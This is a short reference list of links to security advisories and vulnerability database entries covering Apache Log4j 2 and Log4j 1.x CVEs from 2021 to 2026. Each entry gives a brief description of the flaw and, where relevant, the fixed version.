- NVD, CVE-2021-44832 (JDBC Appender JNDI, config-write) — https://nvd.nist.gov/vuln/detail/CVE-2021-44832
- GitLab advisory DB, CVE-2026-34478 (CRLF log injection, fixed 2.25.4) — https://advisories.gitlab.com/maven/org.apache.logging.log4j/log4j-core/CVE-2026-34478/
- GitLab advisory DB, CVE-2026-34480 (XmlLayout forbidden chars, fixed 2.25.4) — https://advisories.gitlab.com/maven/org.apache.logging.log4j/log4j-core/CVE-2026-34480/
- CIRCL CVE DB, CVE-2026-34477 (SocketAppender `verifyHostName` silently ignored, fixed 2.25.4) — https://cve.circl.lu/cve/CVE-2026-34477
- Rapid7 DB, CVE-2025-68161 (SocketAppender no TLS host-name verification, fixed 2.25.3) — https://www.rapid7.com/db/vulnerabilities/cve-2025-68161/
- oss-security, Apache Log4j 2 April 2026 cluster announcement — https://openwall.com/lists/oss-security/2026/04/10/7
- Apache Log4j 1.x SECURITY.md (1.x EOL status, JMSSink/JDBCAppender/Chainsaw) — https://apache.googlesource.com/logging-log4j1/+/refs/heads/master/SECURITY.md
- NVD, CVE-2022-23302 (JMSSink deserialization) — https://nvd.nist.gov/vuln/detail/CVE-2022-23302
- NVD, CVE-2022-23307 (Chainsaw deserialization / CVE-2020-9493) — https://nvd.nist.gov/vuln/detail/CVE-2022-23307
- oss-security, Log4j 1.x January 2022 disclosures — https://openwall.com/lists/oss-security/2022/01/18/3
- Sonatype, "New Log4j 1.x CVEs and Critical Chainsaw Vulnerability" — https://www.sonatype.com/blog/new-log4j-1.x-cves-and-critical-chainsaw-vulnerability-what-to-do
